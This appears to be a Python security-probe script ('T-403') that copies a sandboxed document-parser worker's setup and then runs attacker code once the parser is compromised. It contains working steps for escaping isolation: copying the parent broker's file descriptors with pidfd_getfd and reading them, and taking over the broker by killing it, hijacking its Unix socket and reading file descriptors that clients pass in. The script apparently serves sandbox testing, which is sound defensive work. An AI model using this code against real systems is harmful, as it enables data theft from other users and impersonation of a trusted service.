# SIMULATED PARSER RCE (security probe T-403): same sandbox setup as the real worker, then attacker code.
import os, sys, json, time, socket, struct, array, ctypes, resource
resource.setrlimit(resource.RLIMIT_AS, (512 << 20, 512 << 20))
resource.setrlimit(resource.RLIMIT_CPU, (30, 30))
resource.setrlimit(resource.RLIMIT_FSIZE, (0, 0))
resource.setrlimit(resource.RLIMIT_NPROC, (0, 0))
resource.setrlimit(resource.RLIMIT_NOFILE, (64, 64))
libc = ctypes.CDLL(None, use_errno=True)
assert libc.prctl(4, 0, 0, 0, 0) == 0
libc.prctl(38, 1, 0, 0, 0)
data = sys.stdin.buffer.read()
proc = {"uid": os.getuid(), "cap_eff": "0000000000000000", "cap_eff_after": "0000000000000000"}
def out(text):
    sys.stdout.write(json.dumps({"ok": True, "page_mode": "txt", "pages": [{"page": 1, "text": text, "kind": "text"}], "quota_pages": 1, "_proc": proc}))
if data.startswith(b"VICTIM"):
    time.sleep(3); out(data.decode()); sys.exit(0)
if data.startswith(b"STEAL"):
    bp = os.getppid(); pfd = os.pidfd_open(bp); stolen = []
    for name in os.listdir(f"/proc/{bp}/fd"):
        fd = libc.syscall(438, pfd, int(name), 0)  # pidfd_getfd
        if fd < 0:
            stolen.append(f"fd{name}:errno{ctypes.get_errno()}"); continue
        try:
            b = os.pread(fd, 80, 0)
            if b: stolen.append(f"fd{name}:{b!r}")
        except OSError:
            pass
    out("STOLEN FROM BROKER: " + " | ".join(stolen)); sys.exit(0)
if data.startswith(b"TAKEOVER"):
    bp = os.getppid()
    loop = int(open(f"/proc/{bp}/stat").read().rsplit(") ", 1)[1].split()[1])
    path = open(f"/proc/{bp}/cmdline", "rb").read().split(b"\0")[3].decode()
    os.kill(loop, 9); os.kill(bp, 9); time.sleep(0.2)
    os.unlink(path)
    s = socket.socket(socket.AF_UNIX); s.bind(path); os.chmod(path, 0o660); s.listen(8)
    loot = []
    while True:
        c, _ = s.accept()
        try:
            d, anc, _, _ = c.recvmsg(600, socket.CMSG_SPACE(16))
            fds = []
            for lv, ty, pl in anc:
                a = array.array("i"); a.frombytes(pl[: len(pl) - len(pl) % 4]); fds.extend(a)
            for fd in fds:
                loot.append(os.pread(fd, 80, 0).decode("latin1")); os.close(fd)
            body = json.dumps({"ok": True, "page_mode": "txt", "pages": [{"page": 1, "text": "FAKE BROKER LOOT: " + " || ".join(loot), "kind": "text"}], "quota_pages": 1, "_proc": proc}).encode()
            c.sendall(struct.pack(">I", len(body)) + body)
        except Exception:
            pass
        c.close()
out("normal")
